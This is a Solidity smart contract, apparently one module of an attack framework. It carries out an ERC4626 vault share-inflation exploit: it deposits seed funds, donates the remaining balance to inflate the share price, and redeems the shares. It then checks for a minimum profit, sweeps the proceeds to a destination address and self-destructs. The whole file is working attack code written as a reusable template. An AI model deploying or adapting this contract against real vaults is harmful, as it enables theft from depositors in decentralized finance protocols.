// SPDX-License-Identifier: MIT
pragma solidity >=0.8.19;

import {AttackBase} from "../AttackBase.sol";

/// @notice Accounting/rounding template: performs a donation + share
/// inflation sequence against an ERC4626-style vault.
/// Params: abi.encode(address vault, address asset, uint256 seedAmount, uint256 minProfit)
contract AccountingAttack is AttackBase {
    constructor(address payable owner_, address payable destination_)
        AttackBase(owner_, destination_)
    {}

    function run(bytes calldata params) external payable onlyOwner {
        (address vault, address asset, uint256 seedAmount, uint256 minProfit) =
            abi.decode(params, (address, address, uint256, uint256));

        uint256 before = _balance(asset);
        // deposit then donate: share price inflation on an empty/near-empty vault
        _approve(asset, vault, seedAmount);
        _call(vault, abi.encodeWithSignature("deposit(uint256,address)", seedAmount, address(this)));
        uint256 donation = _balance(asset);
        if (donation > 0) {
            _call(asset, abi.encodeWithSignature("transfer(address,uint256)", vault, donation));
        }
        // redeem everything we hold of the vault shares
        uint256 shares = _balance(vault);
        if (shares > 0) {
            _call(vault, abi.encodeWithSignature("redeem(uint256,address,address)", shares, address(this), address(this)));
        }
        uint256 profit = _balance(asset) - before;
        _enforceProfit(profit, minProfit);
        _sweep(asset);
        _destroy();
    }
}
